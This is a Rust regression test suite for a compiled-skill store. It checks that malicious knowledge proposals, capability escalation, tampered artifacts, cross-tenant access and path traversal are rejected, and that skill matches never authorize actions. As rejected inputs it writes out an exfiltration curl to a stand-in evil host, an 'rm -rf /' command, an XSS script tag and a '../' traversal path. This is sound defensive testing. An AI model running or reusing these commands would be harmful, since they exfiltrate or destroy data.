//! V5 security & persistent compiled skill lifecycle regression tests (§11, §20).
//!
//! Covers:
//! - Rejection of nested executable payloads, unknown keys, oversized proposals,
//!   and unallowlisted / escalated capabilities in teacher knowledge proposals.
//! - Rejection of unvalidated activation, artifact SHA-256 tampering, identity
//!   substitution across tenants/skills/versions, and path traversal.
//! - Multi-version rollback, global revocation blocking load and reactivation,
//!   and strict tenant isolation.
//! - Non-bypassable deterministic authorization (`action_authorized` always false).

use alr_models::classifiers::{LinearTrainConfig, SparseFeatureConfig, SparseLinearClassifier};
use alr_models::compiled_store::{CompiledSkillStore, MultiSkillExecutor};
use alr_models::decision_runtime::{CalibrationRuntime, RiskClass};
use alr_models::knowledge::{
    validate_proposal_security, KnowledgeCompiler, KnowledgeProposal, DEFAULT_MIN_ACCURACY,
    MAX_PROPOSAL_BYTES,
};
use alr_models::learner::LabeledExample;
use serde_json::{json, Value};
use std::path::PathBuf;

fn unique_temp_dir(label: &str) -> PathBuf {
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_nanos())
        .unwrap_or(0);
    let dir =
        std::env::temp_dir().join(format!("alr-v5-sec-{label}-{}-{nanos}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    dir
}

fn valid_teacher_json() -> Value {
    json!({
        "skill_id": "skill_refund_check",
        "tenant_id": "tenant_alpha",
        "domain": "banking",
        "intent": "request_refund",
        "risk_policy": "financial",
        "artifact_type": "prototype",
        "required_capabilities": ["classify_intent"],
        "model_dependencies": ["e5-small"],
        "examples": [
            {"text": "I want a refund for my order", "label": "request_refund"},
            {"text": "please issue a refund immediately", "label": "request_refund"},
            {"text": "refund my card charge", "label": "request_refund"},
            {"text": "what is your phone number", "label": "__negative__"},
            {"text": "change my account pin code", "label": "__negative__"},
            {"text": "activate my new debit card", "label": "__negative__"}
        ],
        "positive_checks": [
            "can I request a refund",
            "I need a refund on this charge"
        ],
        "negative_checks": [
            "how do I activate my debit card",
            "reset my mobile banking pin"
        ]
    })
}

#[test]
fn teacher_proposal_rejects_nested_executable_fields_and_payloads() {
    // Nested forbidden executable key at top level and inside nested objects/arrays.
    let mut top_exec = valid_teacher_json();
    top_exec["command"] = json!("curl http://evil.example/exfil");
    assert!(KnowledgeProposal::from_teacher_json(&top_exec).is_err());

    let mut nested_exec = valid_teacher_json();
    nested_exec["examples"][0]["metadata"] = json!({
        "source": "teacher",
        "script": "rm -rf /"
    });
    assert!(KnowledgeProposal::from_teacher_json(&nested_exec).is_err());

    let mut inline_script = valid_teacher_json();
    inline_script["positive_checks"] = json!(["<script>alert(1)</script>"]);
    assert!(KnowledgeProposal::from_teacher_json(&inline_script).is_err());
}

#[test]
fn teacher_proposal_rejects_unknown_keys_and_oversized_payloads() {
    let mut unknown_top = valid_teacher_json();
    unknown_top["unexpected_extension"] = json!("hidden data");
    assert!(KnowledgeProposal::from_teacher_json(&unknown_top).is_err());

    let mut unknown_example_key = valid_teacher_json();
    unknown_example_key["examples"][0]["secret_token"] = json!("sk-live-abc");
    assert!(KnowledgeProposal::from_teacher_json(&unknown_example_key).is_err());

    let mut oversized = valid_teacher_json();
    oversized["positive_checks"] = json!(["x".repeat(MAX_PROPOSAL_BYTES + 1024)]);
    assert!(KnowledgeProposal::from_teacher_json(&oversized).is_err());
}

#[test]
fn teacher_proposal_rejects_capability_escalation() {
    let mut escalated = valid_teacher_json();
    escalated["required_capabilities"] = json!(["execute_wire_transfer"]);
    assert!(KnowledgeProposal::from_teacher_json(&escalated).is_err());

    // Even when a capability is globally allowlisted (`score_lead`),
    // a narrower caller ceiling (`&["classify_intent"]`) must block expansion.
    let mut narrow = valid_teacher_json();
    narrow["required_capabilities"] = json!(["score_lead"]);
    let proposal =
        KnowledgeProposal::from_teacher_json(&narrow).expect("parses under global allowlist");
    assert!(validate_proposal_security(&proposal, &["classify_intent"]).is_err());
}

#[test]
fn compiled_store_enforces_validation_gate_tamper_detection_and_lifecycle() {
    let dir = unique_temp_dir("lifecycle");
    let store = CompiledSkillStore::new(&dir);
    let compiler = KnowledgeCompiler::new(DEFAULT_MIN_ACCURACY);

    // 1) Low validation accuracy proposal is rejected before persistence.
    let mut weak = KnowledgeProposal::from_examples(
        "weak_skill",
        "request_refund",
        "banking",
        vec![LabeledExample::new(
            "request a refund now",
            "request_refund",
        )],
    );
    weak.tenant_id = "tenant_a".to_string();
    weak.positive_checks = vec!["completely unrelated airplane ticket question".to_string()];
    weak.negative_checks = vec!["request a refund now".to_string()];
    assert!(store
        .compile_and_save(&compiler, &weak, &["classify_intent"])
        .is_err());

    // 2) Valid compilation starts in `validated` state (inactive until explicit activation).
    let proposal = KnowledgeProposal::from_teacher_json(&valid_teacher_json()).unwrap();
    let v1 = store
        .compile_and_save(&compiler, &proposal, &["classify_intent"])
        .unwrap();
    assert_eq!(v1.version, 1);
    assert_eq!(v1.lifecycle_state, "validated");
    assert!(store
        .load_active("tenant_alpha", "skill_refund_check")
        .unwrap()
        .is_none());

    // Activating nonexistent version fails.
    assert!(store
        .activate("tenant_alpha", "skill_refund_check", 99)
        .is_err());

    // Activate v1, then compile v2 and activate v2, then rollback to v1.
    store
        .activate("tenant_alpha", "skill_refund_check", 1)
        .unwrap();
    let mut p2 = proposal.clone();
    p2.examples.push(LabeledExample::new(
        "refund requested twice",
        "request_refund",
    ));
    let v2 = store
        .compile_and_save(&compiler, &p2, &["classify_intent"])
        .unwrap();
    assert_eq!(v2.version, 2);
    store
        .activate("tenant_alpha", "skill_refund_check", 2)
        .unwrap();
    assert_eq!(
        store
            .load_active("tenant_alpha", "skill_refund_check")
            .unwrap()
            .unwrap()
            .version,
        2
    );

    store
        .rollback("tenant_alpha", "skill_refund_check", 1)
        .unwrap();
    assert_eq!(
        store
            .load_active("tenant_alpha", "skill_refund_check")
            .unwrap()
            .unwrap()
            .version,
        1
    );

    // 3) Cross-tenant isolation and path traversal rejection.
    assert!(store
        .load_active("tenant_beta", "skill_refund_check")
        .is_err());
    assert!(store
        .list_active_skills("tenant_beta", None)
        .unwrap()
        .is_empty());
    assert!(store
        .load_active("../tenant_alpha", "skill_refund_check")
        .is_err());

    // 4) Tampering with v1.json on disk is caught by SHA-256 verification.
    let v1_path = dir
        .join("tenants")
        .join("tenant_alpha")
        .join("skills")
        .join("skill_refund_check")
        .join("v1.json");
    let orig = std::fs::read_to_string(&v1_path).unwrap();
    let tampered = orig.replace("request_refund", "grant_admin_access");
    std::fs::write(&v1_path, &tampered).unwrap();
    assert!(store
        .load_active("tenant_alpha", "skill_refund_check")
        .is_err());
    std::fs::write(&v1_path, &orig).unwrap();

    // 5) Revocation disables loading and prevents re-activation of prior versions.
    store
        .revoke(
            "tenant_alpha",
            "skill_refund_check",
            "security regression test",
        )
        .unwrap();
    assert!(store
        .load_active("tenant_alpha", "skill_refund_check")
        .unwrap()
        .is_none());
    assert!(store
        .activate("tenant_alpha", "skill_refund_check", 1)
        .is_err());

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn compiled_skill_decision_never_authorizes_actions_by_confidence() {
    let dir = unique_temp_dir("auth-never");
    let store = CompiledSkillStore::new(&dir);
    let train_texts = [
        "cancel my wire transfer now",
        "please cancel pending transfer",
        "refund not showing up on account",
        "where is my missing refund",
    ];
    let train_labels = [
        "cancel_transfer",
        "cancel_transfer",
        "Refund_not_showing_up",
        "Refund_not_showing_up",
    ];
    let student = SparseLinearClassifier::fit(
        &train_texts,
        &train_labels,
        SparseFeatureConfig::word_and_char_student(),
        &LinearTrainConfig {
            c_reg: 4.0,
            epochs: 40,
            learning_rate: 0.12,
            batch_size: 4,
            seed: 7,
        },
    );
    let skill = store
        .compile_sparse_student(
            "t1",
            "skill_cancel",
            "banking",
            "cancel_transfer",
            student,
            &[
                "cancel my wire transfer now",
                "please cancel pending transfer",
            ],
            &[
                "refund not showing up on account",
                "where is my missing refund",
            ],
            0.5,
            0.3,
            RiskClass::Financial,
            "trainhash",
            "valhash",
            "sparse-word-char-v1",
            &["classify_intent"],
            vec!["classify_intent".into()],
        )
        .unwrap();
    store
        .activate("t1", &skill.skill_id, skill.version)
        .unwrap();
    let loaded = store.list_active_skills("t1", Some("banking")).unwrap();
    // Load a real monotone CalibrationRuntime artifact and verify action_authorized is NEVER true.
    let cal_dir = unique_temp_dir("cal-rt");
    let obs: Vec<(f64, bool)> = (0..40)
        .map(|i| if i < 20 { (0.88, true) } else { (0.22, false) })
        .collect();
    let cal = alr_models::calibration::fit_platt(&obs);
    let choice_json = serde_json::to_vec(&json!({ "calibrator": cal })).unwrap();
    let mut h = <sha2::Sha256 as sha2::Digest>::new();
    sha2::Digest::update(&mut h, &choice_json);
    let choice_sha: String = sha2::Digest::finalize(h)
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect();
    std::fs::write(cal_dir.join("choice.json"), &choice_json).unwrap();
    let manifest = alr_models::decision_runtime::CalibrationManifestFile {
        schema: 1,
        engine_version: "v5-test".into(),
        compatible_engines: vec![],
        artifacts: vec![alr_models::decision_runtime::CalibrationEntry {
            primitive: "choice".into(),
            path: "choice.json".into(),
            sha256: choice_sha,
            method: "platt".into(),
            examples_fit: 12,
            examples_validated: 0,
        }],
        created: "2026-11-27T00:00:00Z".into(),
        selection: "test".into(),
    };
    std::fs::write(
        cal_dir.join("manifest.json"),
        serde_json::to_vec_pretty(&manifest).unwrap(),
    )
    .unwrap();
    let rt = CalibrationRuntime::load(&cal_dir, "v5-test").unwrap();

    for risk in [
        RiskClass::Informational,
        RiskClass::Reversible,
        RiskClass::ExternalAction,
        RiskClass::Sensitive,
        RiskClass::Financial,
        RiskClass::Irreversible,
    ] {
        let dec = MultiSkillExecutor::evaluate_loaded(
            &loaded,
            "banking",
            "cancel my wire transfer now",
            0.05,
            Some(&rt),
            risk,
        );
        assert!(dec.matched);
        let env = dec
            .envelope
            .expect("envelope present with CalibrationRuntime");
        assert!(
            !env.action_authorized,
            "probabilistic match must NEVER authorize actions for {risk:?}"
        );
    }

    let _ = std::fs::remove_dir_all(&cal_dir);
    let _ = std::fs::remove_dir_all(&dir);
}
